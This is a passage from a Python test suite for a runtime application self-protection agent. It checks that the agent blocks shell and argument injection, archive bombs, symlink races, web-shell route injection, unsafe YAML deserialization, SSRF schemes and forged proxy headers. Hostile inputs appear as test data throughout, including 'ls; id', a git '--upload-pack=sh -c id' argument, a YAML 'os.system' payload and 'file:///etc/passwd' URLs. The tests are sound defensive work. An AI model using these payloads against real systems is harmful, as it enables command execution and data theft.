                    with self.assertRaises(RaspSecurityBlocked) as dl_err:
                        ctypes.CDLL("/tmp/xdr_nonexistent_memshell.so")
                    self.assertEqual(dl_err.exception.rule_id, "python.ctypes.dlopen")

                    # String subprocess.Popen args handled safely & blocked
                    with self.assertRaises(RaspSecurityBlocked) as popen_str_err:
                        sys.audit("subprocess.Popen", None, "ls; id", None, None)
                    self.assertEqual(popen_str_err.exception.rule_id, "cmd.shell_injection")

                    with self.assertRaises(RaspSecurityBlocked) as popen_sh_err:
                        sys.audit("subprocess.Popen", "/bin/sh", "ls; id", None, None)
                    self.assertEqual(popen_sh_err.exception.rule_id, "cmd.shell_injection")

                    with self.assertRaises(RaspSecurityBlocked) as popen_git_err:
                        sys.audit(
                            "subprocess.Popen",
                            None,
                            "git clone '--upload-pack=sh -c id' repo",
                            None,
                            None,
                        )
                    self.assertEqual(popen_git_err.exception.rule_id, "cmd.arg_injection")

                    # None args in subprocess.Popen audit MUST NOT crash with TypeError
                    sys.audit("subprocess.Popen", None, None, None, None)

    # ------------------------------------------------------------------
    # 15. H-12 Regression: Archive Bomb Caps & Pass 1 -> Pass 2 Symlink TOCTOU
    # ------------------------------------------------------------------

    def test_15_h12_archive_bombs_and_symlink_toctou(self) -> None:
        with RaspAgent({"service_name": "py-h12-fs-test"}) as agent:
            with tempfile.TemporaryDirectory() as tmpdir:
                tmp_path = Path(tmpdir)

                # (a) ZIP entry-count bomb blocked atomically (0 files written)
                many_zip = io.BytesIO()
                with zipfile.ZipFile(many_zip, "w") as zf:
                    for i in range(6):
                        zf.writestr(f"f{i}.txt", b"x")
                many_zip.seek(0)
                dir_many = tmp_path / "zip_many"
                with self.assertRaises(RaspSecurityBlocked) as zm_err:
                    safe_extract_zip(many_zip, dir_many, agent=agent, max_entries=5)
                self.assertEqual(
                    zm_err.exception.rule_id,
                    "python.archive.bomb_entry_limit"[:28],
                )
                self.assertEqual(list(dir_many.iterdir()), [])

                # (b) ZIP total decompressed bytes cap (both declared & forged header stream)
                big_zip = io.BytesIO()
                with zipfile.ZipFile(big_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                    zf.writestr("big.bin", b"A" * 16384)
                big_zip.seek(0)
                dir_big = tmp_path / "zip_big"
                with self.assertRaises(RaspSecurityBlocked) as zb_err:
                    safe_extract_zip(big_zip, dir_big, agent=agent, max_total_bytes=256)
                self.assertEqual(
                    zb_err.exception.rule_id,
                    "python.archive.bomb_size_limit"[:28],
                )
                self.assertEqual(list(dir_big.iterdir()), [])

                # Streaming check even when actual inflated bytes exceed declared header `file_size`
                tiny_hdr_zip = io.BytesIO()
                with zipfile.ZipFile(tiny_hdr_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                    zf.writestr("big.bin", b"A" * 16)
                tiny_hdr_zip.seek(0)

                class _InflatingBombZip(zipfile.ZipFile):
                    def open(self, name: Any, mode: str = "r", *a: Any, **kw: Any) -> Any:
                        return io.BytesIO(b"A" * 1024)

                with _InflatingBombZip(tiny_hdr_zip, "r") as zf:
                    with self.assertRaises(RaspSecurityBlocked) as zf_err:
                        safe_extract_zip(zf, dir_big, agent=agent, max_total_bytes=256)
                    self.assertEqual(
                        zf_err.exception.rule_id,
                        "python.archive.bomb_size_limit"[:28],
                    )
                self.assertFalse((dir_big / "big.bin").exists())

                # (c) TAR entry-count and total-bytes bombs blocked
                many_tar = io.BytesIO()
                with tarfile.open(fileobj=many_tar, mode="w") as tf:
                    for i in range(6):
                        info = tarfile.TarInfo(name=f"t{i}.txt")
                        info.size = 1
                        tf.addfile(info, io.BytesIO(b"x"))
                many_tar.seek(0)
                with self.assertRaises(RaspSecurityBlocked) as tm_err:
                    safe_extract_tar(many_tar, tmp_path / "tar_many", agent=agent, max_entries=5)
                self.assertEqual(
                    tm_err.exception.rule_id,
                    "python.archive.bomb_entry_limit"[:28],
                )

                big_tar = io.BytesIO()
                with tarfile.open(fileobj=big_tar, mode="w") as tf:
                    payload = b"B" * 512
                    info = tarfile.TarInfo(name="big.bin")
                    info.size = len(payload)
                    tf.addfile(info, io.BytesIO(payload))
                big_tar.seek(0)
                with self.assertRaises(RaspSecurityBlocked) as tb_err:
                    safe_extract_tar(big_tar, tmp_path / "tar_big", agent=agent, max_total_bytes=256)
                self.assertEqual(
                    tb_err.exception.rule_id,
                    "python.archive.bomb_size_limit"[:28],
                )

                # (d) Real Pass 1 -> Pass 2 Symlink TOCTOU race defeated by O_NOFOLLOW (ZIP & TAR)
                outside = tmp_path / "outside_secret.txt"
                outside.write_text("KEEP-INTACT", encoding="utf-8")

                race_zip_buf = io.BytesIO()
                with zipfile.ZipFile(race_zip_buf, "w") as zf:
                    zf.writestr("first.txt", b"ok")
                    zf.writestr("victim.txt", b"OVERWRITTEN")
                race_zip_buf.seek(0)

                dir_race_zip = tmp_path / "race_zip"

                class _RaceZipFile(zipfile.ZipFile):
                    def open(self, name: Any, mode: str = "r", *a: Any, **kw: Any) -> Any:
                        entry = name.filename if isinstance(name, zipfile.ZipInfo) else str(name)
                        if entry == "first.txt":
                            # Plant symlink AFTER Pass 1 validated `victim.txt` and BEFORE Pass 2 opens it!
                            os.symlink(outside, dir_race_zip / "victim.txt")
                        return super().open(name, mode, *a, **kw)

                with _RaceZipFile(race_zip_buf, "r") as rzf:
                    with self.assertRaises(RaspSecurityBlocked) as zrace_err:
                        safe_extract_zip(rzf, dir_race_zip, agent=agent)
                    self.assertEqual(
                        zrace_err.exception.rule_id,
                        "python.archive.symlink_toctou"[:28],
                    )
                self.assertEqual(outside.read_text(encoding="utf-8"), "KEEP-INTACT")

                # Verify extracted benign file has strict 0o600 permissions on POSIX
                if os.name == "posix":
                    mode_bits = stat.S_IMODE((dir_race_zip / "first.txt").stat().st_mode)
                    self.assertEqual(mode_bits, 0o600)

                # Same Pass 1 -> Pass 2 Symlink TOCTOU race test for TAR
                race_tar_buf = io.BytesIO()
                with tarfile.open(fileobj=race_tar_buf, mode="w") as tf:
                    for fname, content in (("first.txt", b"ok"), ("victim.txt", b"OVERWRITTEN")):
                        ti = tarfile.TarInfo(name=fname)
                        ti.size = len(content)
                        tf.addfile(ti, io.BytesIO(content))
                race_tar_buf.seek(0)

                dir_race_tar = tmp_path / "race_tar"
                with tarfile.open(fileobj=race_tar_buf, mode="r:") as rtf:
                    orig_extractfile = rtf.extractfile

                    def _racing_extractfile(member: Any) -> Any:
                        if getattr(member, "name", "") == "first.txt":
                            os.symlink(outside, dir_race_tar / "victim.txt")
                        return orig_extractfile(member)

                    rtf.extractfile = _racing_extractfile  # type: ignore[method-assign]
                    with self.assertRaises(RaspSecurityBlocked) as trace_err:
                        safe_extract_tar(rtf, dir_race_tar, agent=agent)
                    self.assertEqual(
                        trace_err.exception.rule_id,
                        "python.archive.symlink_toctou"[:28],
                    )
                self.assertEqual(outside.read_text(encoding="utf-8"), "KEEP-INTACT")

    # ------------------------------------------------------------------
    # 16. L-04 Regression: Direct Route Container Proxies & Spoofed YAML SafeLoader
    # ------------------------------------------------------------------

    def test_16_l04_direct_route_mutation_proxies_and_yaml_spoofing(self) -> None:
        with RaspAgent({"service_name": "py-l04-test"}) as agent:
            # (a) Flask view_functions & before_request_funcs + Starlette router.routes proxies
            flask_app = protect_web_app(_MockFlaskDirectApp(), agent=agent)
            starlette_app = protect_web_app(_MockStarletteApp(), agent=agent)
            # Idempotent double-wrap must stay healthy
            protect_web_app(flask_app, agent=agent)
            protect_web_app(starlette_app, agent=agent)

            self.assertIsInstance(flask_app.view_functions, dict)
            self.assertIsInstance(flask_app.before_request_funcs, dict)
            self.assertIsInstance(starlette_app.router.routes, list)

            def home_handler() -> str:
                return "home"

            def evil_memshell() -> str:
                return "pwned"

            # Startup mutations (outside RequestScope) succeed cleanly
            flask_app.view_functions["home"] = home_handler
            flask_app.before_request_funcs[None].append(home_handler)
            starlette_app.router.routes.append(_MockRoute("/home", home_handler))
            self.assertIn("home", flask_app.view_functions)
            self.assertEqual(len(flask_app.before_request_funcs[None]), 1)
            self.assertEqual(len(starlette_app.router.routes), 1)

            # Mid-request direct mutations BLOCKED + forensic dump staged
            req = RequestContext(request_id="req-l04-memshell", route="/api/upload")
            with RequestScope(req):
                with self.assertRaises(RaspSecurityBlocked) as vf_err:
                    flask_app.view_functions["cmd"] = evil_memshell
                self.assertEqual(
                    vf_err.exception.rule_id,
                    "python.memshell.dynamic_route"[:28],
                )
                self.assertNotIn("cmd", flask_app.view_functions)

                with self.assertRaises(RaspSecurityBlocked):
                    flask_app.view_functions.update({"cmd2": evil_memshell})

                with self.assertRaises(RaspSecurityBlocked) as br_err:
                    flask_app.before_request_funcs[None].append(evil_memshell)
                self.assertEqual(
                    br_err.exception.rule_id,
                    "python.memshell.dynamic_route"[:28],
                )
                self.assertEqual(len(flask_app.before_request_funcs[None]), 1)

                with self.assertRaises(RaspSecurityBlocked):
                    flask_app.before_request_funcs[None] = [evil_memshell]

                with self.assertRaises(RaspSecurityBlocked):
                    flask_app.before_request_funcs.setdefault("bp", []).append(evil_memshell)

                with self.assertRaises(RaspSecurityBlocked) as st_err:
                    starlette_app.router.routes.append(_MockRoute("/cmd", evil_memshell))
                self.assertEqual(
                    st_err.exception.rule_id,
                    "python.memshell.dynamic_route"[:28],
                )
                self.assertEqual(len(starlette_app.router.routes), 1)

                with self.assertRaises(RaspSecurityBlocked):
                    starlette_app.router.routes.insert(0, _MockRoute("/cmd2", evil_memshell))

                with self.assertRaises(RaspSecurityBlocked):
                    starlette_app.router.routes += [_MockRoute("/cmd3", evil_memshell)]

            self.assertGreaterEqual(agent.health()["stagedDumps"], 1)

            # (b) Spoofed YAML `class SafeLoader(UnsafeLoader)` rejected; authentic allowed
            FakeUnsafeLoader = type("UnsafeLoader", (), {"__module__": "yaml.loader"})
            AuthenticSafeLoader = type("SafeLoader", (), {"__module__": "yaml.loader"})
            AuthenticCSafeLoader = type("CSafeLoader", (), {"__module__": "yaml.cyaml"})

            class SpoofedSafeLoader(FakeUnsafeLoader):  # type: ignore[misc,valid-type]
                pass

            class ModuleSpoofedSafeLoader(FakeUnsafeLoader):  # type: ignore[misc,valid-type]
                __module__ = "yaml.loader"

            ModuleSpoofedSafeLoader.__name__ = "SafeLoader"
            SpoofedSafeLoader.__name__ = "SafeLoader"

            FakeYamlModSafe = type("SafeLoader", (), {"__module__": "yaml_evil"})

            self.assertEqual(
                check_yaml_load(AuthenticSafeLoader, "a: 1", agent=agent).action,
                VerdictAction.ALLOW,
            )
            self.assertEqual(
                check_yaml_load(AuthenticCSafeLoader, "a: 1", agent=agent).action,
                VerdictAction.ALLOW,
            )
            self.assertEqual(
                check_yaml_load("yaml.SafeLoader", "a: 1", agent=agent).action,
                VerdictAction.ALLOW,
            )

            for bad_loader in (
                SpoofedSafeLoader,
                ModuleSpoofedSafeLoader,
                FakeYamlModSafe,
                "evil.SafeLoader",
                "yaml_evil.SafeLoader",
            ):
                with self.assertRaises(RaspSecurityBlocked, msg=f"allowed spoof: {bad_loader}") as y_err:
                    check_yaml_load(bad_loader, "!!python/object/apply:os.system ['id']", agent=agent)
                self.assertEqual(y_err.exception.rule_id, "python.yaml.unsafe_loader")

            # `check_yaml_unsafe_load` always blocks
            with self.assertRaises(RaspSecurityBlocked) as ul_err:
                check_yaml_unsafe_load("!!python/object/apply:os.system ['id']", agent=agent)
            self.assertEqual(ul_err.exception.rule_id, "python.yaml.unsafe_loader")

            # `safe_yaml_load` & `safe_yaml_load_all`
            called_load_all = False

            class _FakeYamlModule:
                @staticmethod
                def load(stream: Any, Loader: Any = None) -> dict[str, Any]:
                    return {"loaded": stream, "loader": Loader.__name__}

                @staticmethod
                def load_all(stream: Any, Loader: Any = None) -> list[dict[str, Any]]:
                    nonlocal called_load_all
                    called_load_all = True
                    return [{"doc": 1}, {"doc": 2}]

            res_single = safe_yaml_load(
                "k: v",
                Loader=AuthenticSafeLoader,
                yaml_module=_FakeYamlModule,
                agent=agent,
            )
            self.assertEqual(res_single["loader"], "SafeLoader")

            with self.assertRaises(RaspSecurityBlocked):
                safe_yaml_load_all(
                    "k: v",
                    Loader=SpoofedSafeLoader,
                    yaml_module=_FakeYamlModule,
                    agent=agent,
                )
            self.assertFalse(called_load_all)

            docs = safe_yaml_load_all(
                "a: 1\n---\nb: 2",
                Loader=AuthenticSafeLoader,
                yaml_module=_FakeYamlModule,
                agent=agent,
            )
            self.assertTrue(called_load_all)
            self.assertEqual(docs, [{"doc": 1}, {"doc": 2}])

    # ------------------------------------------------------------------
    # 17. REV-H14 Regression: Pickle Allowlist Unsigned Gating & Signed DSSE `raw_policy`
    # ------------------------------------------------------------------

    def test_17_rev_h14_pickle_allowlist_unsigned_gating_and_dsse_raw_policy(self) -> None:
        # Minimal stdlib-only RFC 8032 Ed25519 signer for live DSSE verification tests.
        p = 2**255 - 19
        l_order = 2**252 + 27742317777372353535851937790883648493
        d_const = (-121665 * pow(121666, p - 2, p)) % p
        by = (4 * pow(5, p - 2, p)) % p
        bx2 = ((by * by - 1) * pow(d_const * by * by + 1, p - 2, p)) % p
        bx = pow(bx2, (p + 3) // 8, p)
        if (bx * bx - bx2) % p != 0:
            bx = (bx * pow(2, (p - 1) // 4, p)) % p
        if bx % 2 != 0:
            bx = p - bx
        base_pt = (bx, by, 1, (bx * by) % p)

        def _ed_add(
            pt1: tuple[int, int, int, int], pt2: tuple[int, int, int, int]
        ) -> tuple[int, int, int, int]:
            x1, y1, z1, t1 = pt1
            x2, y2, z2, t2 = pt2
            a = ((y1 - x1) * (y2 - x2)) % p
            b = ((y1 + x1) * (y2 + x2)) % p
            c = (2 * t1 * t2 * d_const) % p
            d_val = (2 * z1 * z2) % p
            e = (b - a) % p
            f = (d_val - c) % p
            g = (d_val + c) % p
            h = (b + a) % p
            return ((e * f) % p, (g * h) % p, (f * g) % p, (e * h) % p)

        def _ed_mul(pt: tuple[int, int, int, int], s: int) -> tuple[int, int, int, int]:
            q_pt = (0, 1, 1, 0)
            cur = pt
            while s > 0:
                if s & 1:
                    q_pt = _ed_add(q_pt, cur)
                cur = _ed_add(cur, cur)
                s >>= 1
            return q_pt

        def _ed_encode(pt: tuple[int, int, int, int]) -> bytes:
            x, y, z, _ = pt
            zi = pow(z, p - 2, p)
            xe = (x * zi) % p
            ye = (y * zi) % p
            return (ye | ((xe & 1) << 255)).to_bytes(32, "little")

        def _ed25519_keypair(seed: bytes) -> tuple[bytes, bytes]:
            h = hashlib.sha512(seed).digest()
            scalar = int.from_bytes(h[:32], "little")
            scalar &= (1 << 254) - 8
            scalar |= 1 << 254
            return seed, _ed_encode(_ed_mul(base_pt, scalar))

        def _ed25519_sign(seed: bytes, pub: bytes, msg: bytes) -> bytes:
            h = hashlib.sha512(seed).digest()
            scalar = int.from_bytes(h[:32], "little")
            scalar &= (1 << 254) - 8
            scalar |= 1 << 254
            r = int.from_bytes(hashlib.sha512(h[32:] + msg).digest(), "little") % l_order
            r_enc = _ed_encode(_ed_mul(base_pt, r))
            k = int.from_bytes(hashlib.sha512(r_enc + pub + msg).digest(), "little") % l_order
            s = (r + k * scalar) % l_order
            return r_enc + s.to_bytes(32, "little")

        def _sign_dsse(
            seed: bytes,
            pub: bytes,
            version: int,
            raw_policy_dict: dict[str, Any],
            *,
            urlsafe_unpadded: bool = False,
        ) -> str:
            payload_type = "application/vnd.xdr.policy-bundle.v1+json"
            bundle = {
                "scope": "fleet",
                "policy_kind": "app_policy",
                "policy_version": version,
                "key_epoch": 1,
                "raw_policy": json.dumps(raw_policy_dict),
            }
            payload_bytes = json.dumps(bundle).encode("utf-8")
            pae = (
                f"DSSEv1 {len(payload_type)} {payload_type} {len(payload_bytes)} ".encode(
                    "ascii"
                )
                + payload_bytes
            )
            sig = _ed25519_sign(seed, pub, pae)
            keyid = hashlib.sha256(pub).hexdigest()
            if urlsafe_unpadded:
                payload_b64 = base64.urlsafe_b64encode(payload_bytes).decode("ascii").rstrip("=")
            else:
                payload_b64 = base64.b64encode(payload_bytes).decode("ascii")
            return json.dumps(
                {
                    "payloadType": payload_type,
                    "payload": payload_b64,
                    "signatures": [
                        {
                            "keyid": keyid,
                            "sig": base64.b64encode(sig).decode("ascii"),
                        }
                    ],
                }
            )

        local_policy = json.dumps(
            {
                "version": 1,
                "mode": "compatible",
                "runtime_overrides": {
                    "python": {"allowed_pickle_modules": ["myapp.unsigned_mod"]}
                },
            }
        )

        # (a) When allow_unsigned_local_policy is False (default), initial_policy_json MUST NOT
        #     widen allowed_pickle_modules!
        with RaspAgent(
            {
                "service_name": "py-rev-h14-default",
                "initial_policy_json": local_policy,
            }
        ) as strict_agent:
            self.assertEqual(strict_agent.allowed_pickle_modules, frozenset())

        # (b) When allow_unsigned_local_policy is explicitly True, initial_policy_json applies.
        with RaspAgent(
            {
                "service_name": "py-rev-h14-local",
                "allow_unsigned_local_policy": True,
                "initial_policy_json": local_policy,
            }
        ) as local_agent:
            self.assertEqual(
                local_agent.allowed_pickle_modules,
                frozenset({"myapp.unsigned_mod"}),
            )

        # (c) Signed DSSE PolicyBundlePayload with raw_policy JSON string (both standard and
        #     URL-safe unpadded base64) extracts allowed_pickle_modules accurately without wiping!
        seed, pub = _ed25519_keypair(b"\x22" * 32)
        trust_json = json.dumps(
            {
                "policy_signer": {
                    "pubkey": pub.hex(),
                    "key_epoch": 1,
                    "min_valid_key_epoch": 1,
                }
            }
        )

        dsse_v2 = _sign_dsse(
            seed,
            pub,
            2,
            {
                "version": 2,
                "mode": "compatible",
                "runtime_overrides": {
                    "python": {"allowed_pickle_modules": ["myapp.signed_models", "myapp.dto"]}
                },
            },
            urlsafe_unpadded=False,
        )
        # Also verify URL-safe unpadded base64 decoding directly in extractor.
        dsse_v3_urlsafe = _sign_dsse(
            seed,
            pub,
            3,
            {
                "version": 3,
                "mode": "compatible",
                "runtime_overrides": {
                    "python": {"allowed_pickle_modules": ["myapp.urlsafe_models"]}
                },
            },
            urlsafe_unpadded=True,
        )
        self.assertEqual(
            _extract_allowed_pickle_modules_from_dsse(dsse_v3_urlsafe.encode("utf-8")),
            frozenset({"myapp.urlsafe_models"}),
        )

        with RaspAgent(
            {
                "service_name": "py-rev-h14-dsse",
                "trust_state_json": trust_json,
            }
        ) as dsse_agent:
            self.assertEqual(dsse_agent.allowed_pickle_modules, frozenset())
            dsse_agent.apply_policy_dsse(dsse_v2)
            self.assertEqual(
                dsse_agent.allowed_pickle_modules,
                frozenset({"myapp.signed_models", "myapp.dto"}),
            )
            self.assertEqual(dsse_agent.health()["appliedAppPolicyVersion"], 2)

            dsse_v3_std = _sign_dsse(
                seed,
                pub,
                3,
                {
                    "version": 3,
                    "mode": "compatible",
                    "runtime_overrides": {
                        "python": {"allowed_pickle_modules": ["myapp.v3_models"]}
                    },
                },
                urlsafe_unpadded=False,
            )
            dsse_agent.apply_policy_dsse(dsse_v3_std)
            self.assertEqual(
                dsse_agent.allowed_pickle_modules,
                frozenset({"myapp.v3_models"}),
            )
            self.assertEqual(dsse_agent.health()["appliedAppPolicyVersion"], 3)

    # ------------------------------------------------------------------
    # 18. REV-H15 Regression: SSRF Scheme Enforcement & ZIP Destination FD Cleanup
    # ------------------------------------------------------------------

    def test_18_rev_h15_ssrf_scheme_enforcement_and_zip_fd_cleanup(self) -> None:
        allow_loopback_policy = json.dumps(
            {
                "version": 1,
                "mode": "compatible",
                "ssrf_policy": {"allowed_cidrs": ["127.0.0.0/8"]},
            }
        )
        with RaspAgent(
            {
                "service_name": "py-rev-h15-ssrf",
                "allow_unsigned_local_policy": True,
                "initial_policy_json": allow_loopback_policy,
            }
        ) as agent:
            # (a) Direct non-HTTP/HTTPS schemes MUST be blocked!
            for bad_url in (
                "file:///etc/passwd",
                "FILE:///etc/passwd",
                "ftp://example.com/resource",
                "data:text/plain,hello",
                "gopher://127.0.0.1:6379/_INFO",
            ):
                with self.assertRaises(RaspSecurityBlocked, msg=f"failed to block {bad_url}") as err:
                    safe_urlopen(bad_url, agent=agent)
                self.assertEqual(err.exception.rule_id, "python.ssrf.bad_scheme")

            # (b) HTTP 302 redirects to file://, ftp://, data: MUST be blocked in _SafeRedirectHandler!
            redirect_targets = {
                "/redir-file": "file:///etc/passwd",
                "/redir-ftp": "ftp://example.com/file.txt",
                "/redir-data": "data:text/plain,secret",
                "/ok": "",
            }

            class _RedirectHandler(http.server.BaseHTTPRequestHandler):
                def do_GET(self) -> None:
                    loc = redirect_targets.get(self.path)
                    if loc:
                        self.send_response(302)
                        self.send_header("Location", loc)
                        self.end_headers()
                        return
                    self.send_response(200)
                    self.send_header("Content-Type", "text/plain")
                    self.end_headers()
                    self.wfile.write(b"ok-http")

                def log_message(self, format: str, *args: Any) -> None:
                    return

            server = http.server.HTTPServer(("127.0.0.1", 0), _RedirectHandler)
            port = server.server_address[1]
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()
            try:
                # Benign HTTP (including uppercase scheme) works cleanly.
                with safe_urlopen(f"HTTP://127.0.0.1:{port}/ok", agent=agent) as resp:
                    self.assertEqual(resp.read(), b"ok-http")

                for path in ("/redir-file", "/redir-ftp", "/redir-data"):
                    with self.assertRaises(
                        RaspSecurityBlocked, msg=f"redirect {path} was not blocked"
                    ) as redir_err:
                        safe_urlopen(f"http://127.0.0.1:{port}{path}", agent=agent)
                    self.assertEqual(
                        redir_err.exception.rule_id,
                        "python.ssrf.bad_scheme",
                    )
            finally:
                server.shutdown()
                server.server_close()
                thread.join(timeout=2)

            # (c) safe_extract_zip MUST close destination file descriptor if zf.open() raises!
            zip_buf = io.BytesIO()
            with zipfile.ZipFile(zip_buf, "w") as zf:
                zf.writestr("secret.txt", b"encrypted-placeholder")
            zip_buf.seek(0)

            class _FailingOpenZipFile(zipfile.ZipFile):
                def open(self, name: Any, mode: str = "r", *a: Any, **kw: Any) -> Any:
                    raise RuntimeError("File 'secret.txt' is encrypted, password required")

            opened_handles: list[Any] = []
            orig_open_safe = _fs_mod._open_safe_extract_file

            def _tracking_open_safe(*args: Any, **kwargs: Any) -> Any:
                fh = orig_open_safe(*args, **kwargs)
                if fh is not None:
                    opened_handles.append(fh)
                return fh

            with tempfile.TemporaryDirectory() as tmpdir:
                dest = Path(tmpdir) / "out"
                with (
                    mock.patch.object(_fs_mod, "_open_safe_extract_file", side_effect=_tracking_open_safe),
                    _FailingOpenZipFile(zip_buf, "r") as bad_zf,
                ):
                    with self.assertRaises(RuntimeError):
                        safe_extract_zip(bad_zf, dest, agent=agent)

                self.assertEqual(len(opened_handles), 1)
                self.assertTrue(
                    opened_handles[0].closed,
                    "destination file handle leaked when zf.open() raised",
                )
                self.assertFalse(
                    (dest / "secret.txt").exists(),
                    "incomplete target file must be unlinked after zf.open() error",
                )

    def test_19_client_ip_blocklist_proxy_trust_xff_cap_exempt_and_env(self) -> None:
        """Verifies trusted client IP blocklist, cap-exempt rightmost XFF retention
        (R1-CRIT-01), unconfigured proxy degradation, observe_only, and env passthrough
        (R1-LOW-01) across WSGI and ASGI middlewares."""
        from xdr_rasp.context.scope import (
            MAX_XFF_HEADERS,
            MAX_XFF_TOTAL_BYTES,
            retain_request_headers,
        )

        # Unit checks on RequestContext.is_present() and cap-exempt rightmost XFF retention.
        self.assertTrue(RequestContext(peer_ip="192.0.2.1").is_present())
        self.assertFalse(RequestContext().is_present())

        # Oversized single XFF (> 4 KiB) truncates from LEFT on comma boundary, preserving rightmost hops.
        huge_xff = ("203.0.113.1, " * 400) + "198.51.100.7, 10.0.0.1"
        retained_huge = retain_request_headers(
            [(f"x-pad-{i:02d}", "v") for i in range(65)] + [("x-forwarded-for", huge_xff)]
        )
        retained_xff_vals = [v for k, v in retained_huge if k.lower() == "x-forwarded-for"]
        retained_non_xff = [k for k, _ in retained_huge if k.lower() != "x-forwarded-for"]
        self.assertEqual(len(retained_non_xff), 64)
        self.assertEqual(len(retained_xff_vals), 1)
        self.assertLessEqual(len(retained_xff_vals[0].encode("utf-8")), MAX_XFF_TOTAL_BYTES)
        self.assertTrue(retained_xff_vals[0].endswith("198.51.100.7, 10.0.0.1"))

        # More than 16 XFF headers keeps the RIGHTMOST 16 in wire order.
        many_xff = [(f"x-forwarded-for", f"203.0.113.{i}") for i in range(19)] + [
            ("x-forwarded-for", "198.51.100.7, 10.0.0.1")
        ]
        retained_many = retain_request_headers(many_xff)
        self.assertEqual(len(retained_many), MAX_XFF_HEADERS)
        self.assertEqual(retained_many[-1][1], "198.51.100.7, 10.0.0.1")

        compat_policy = json.dumps(
            {
                "version": 1,
                "mode": "compatible",
                "sinks": {"virtual_patches": False},
                "blocked_client_cidrs": ["198.51.100.0/24"],
            }
        )
        obs_policy = json.dumps(
            {
                "version": 1,
                "mode": "observe_only",
                "sinks": {"virtual_patches": False},
                "blocked_client_cidrs": ["198.51.100.0/24"],
            }
        )

        def _run_wsgi(
            agent: RaspAgent,
            *,
            remote_addr: str,
            headers: list[tuple[str, str]],
        ) -> tuple[str, bytes, RequestContext | None]:
            observed_ctx: list[RequestContext | None] = []

            def app(environ: dict[str, Any], start_response: Any) -> list[bytes]:
                observed_ctx.append(current_request())
                start_response("200 OK", [("Content-Type", "text/plain")])
                return [b"ok"]

            env = _make_wsgi_environ(
                method="GET",
                path="/api/orders",
                remote_addr=remote_addr,
            )
            for k, v in headers:
                env["HTTP_" + k.upper().replace("-", "_")] = v

            captured: dict[str, Any] = {}

            def start_response(status: str, resp_headers: Any, exc_info: Any = None) -> None:
                captured["status"] = status

            mw = WSGIRaspMiddleware(app, agent=agent)
            body = b"".join(mw(env, start_response))
            return captured["status"], body, observed_ctx[0] if observed_ctx else None

        async def _run_asgi(
            agent: RaspAgent,
            *,
            client_ip: str,
            headers: list[tuple[str, str]],
        ) -> tuple[int, bytes, RequestContext | None]:
            observed_ctx: list[RequestContext | None] = []

            async def app(scope: dict[str, Any], receive: Any, send: Any) -> None:
                observed_ctx.append(current_request())
                await send({"type": "http.response.start", "status": 200, "headers": []})
                await send({"type": "http.response.body", "body": b"ok", "more_body": False})

            sent: list[dict[str, Any]] = []

            async def receive() -> dict[str, Any]:
                return {"type": "http.request", "body": b"", "more_body": False}

            async def send(msg: dict[str, Any]) -> None:
                sent.append(msg)

            scope = {
                "type": "http",
                "method": "GET",
                "path": "/api/orders",
                "root_path": "",
                "query_string": b"",
                "client": (client_ip, 54321),
                "headers": [
                    (k.lower().encode("ascii"), v.encode("latin-1"))
                    for k, v in headers
                ],
            }
            mw = ASGIRaspMiddleware(app, agent=agent)
            await mw(scope, receive, send)
            status = sent[0]["status"]
            body = b"".join(m.get("body", b"") for m in sent if m["type"] == "http.response.body")
            return status, body, observed_ctx[0] if observed_ctx else None

        # 1. Without `trusted_proxies`: public direct peer + forged XFF NOT blocked (no degradation);
        #    private peer + forged XFF NOT blocked AND sets degradeReason.
        for transport in ("wsgi", "asgi"):
            with RaspAgent(
                {
                    "service_name": f"py-ipblock-noproxy-{transport}",
                    "allow_unsigned_local_policy": True,
                    "initial_policy_json": compat_policy,
                }
            ) as agent_no_proxy:
                forged_headers = [("X-Forwarded-For", "198.51.100.7")]
                if transport == "wsgi":
                    st_pub, _, ctx_pub = _run_wsgi(
                        agent_no_proxy,
                        remote_addr="192.0.2.1",
                        headers=forged_headers,
                    )
                    self.assertTrue(st_pub.startswith("200 "))
                else:
                    st_pub_i, _, ctx_pub = asyncio.run(
                        _run_asgi(
                            agent_no_proxy,
                            client_ip="192.0.2.1",
                            headers=forged_headers,
                        )
                    )
                    self.assertEqual(st_pub_i, 200)

                assert ctx_pub is not None
                self.assertEqual(ctx_pub.peer_ip, "192.0.2.1")
                self.assertEqual(ctx_pub.client_ip, "192.0.2.1")
                h_pub = agent_no_proxy.health()
                self.assertEqual(h_pub["healthState"], "active")
                self.assertNotIn("degradeReason", h_pub)

                if transport == "wsgi":
                    st_priv, _, ctx_priv = _run_wsgi(
                        agent_no_proxy,
                        remote_addr="10.0.0.5",
                        headers=forged_headers,
                    )
                    self.assertTrue(st_priv.startswith("200 "))
                else:
                    st_priv_i, _, ctx_priv = asyncio.run(
                        _run_asgi(
                            agent_no_proxy,
                            client_ip="10.0.0.5",
                            headers=forged_headers,
                        )
                    )
                    self.assertEqual(st_priv_i, 200)

                assert ctx_priv is not None
                self.assertEqual(ctx_priv.peer_ip, "10.0.0.5")
                self.assertEqual(ctx_priv.client_ip, "10.0.0.5")
                h_priv = agent_no_proxy.health()
                self.assertEqual(h_priv["healthState"], "degraded")
                self.assertEqual(
                    h_priv.get("degradeReason"),
                    "untrusted_xff_proxy_unconfigured",
                )

                # Pre-verified caller (`client_ip_trust = 2`) emits TAG_CLIENT_IP_TRUST and blocks.
                v_pre = agent_no_proxy.check_entry(
                    RequestContext(
                        request_id="req-preverified",
                        client_ip="198.51.100.9",
                        peer_ip="10.0.0.5",
                        client_ip_trust=2,
                        method="GET",
                        path="/api/orders",
                        route="/api/orders",
                    ),
                    raise_on_block=False,
                )
                self.assertEqual(v_pre.action, VerdictAction.BLOCK_REQUEST)
                self.assertEqual(v_pre.http_status, 403)

        # 2. With `trusted_proxies = "192.0.2.0/24,10.0.0.0/8"` AND 65 dummy padding headers
        #    BEFORE `X-Forwarded-For: 203.0.113.9, 198.51.100.7, 10.0.0.1` (R1-CRIT-01):
        #    XFF is NOT evicted, 198.51.100.7 is extracted right-to-left, and HTTP 403 + OCSF 6003 emitted.
        padded_headers = [(f"X-Dummy-{i:02d}", f"val-{i}") for i in range(65)] + [
            ("X-Forwarded-For", "203.0.113.9, 198.51.100.7, 10.0.0.1")
        ]
        for transport in ("wsgi", "asgi"):
            with RaspAgent(
                {
                    "service_name": f"py-ipblock-trusted-{transport}",
                    "trusted_proxies": "192.0.2.0/24,10.0.0.0/8",
                    "allow_unsigned_local_policy": True,
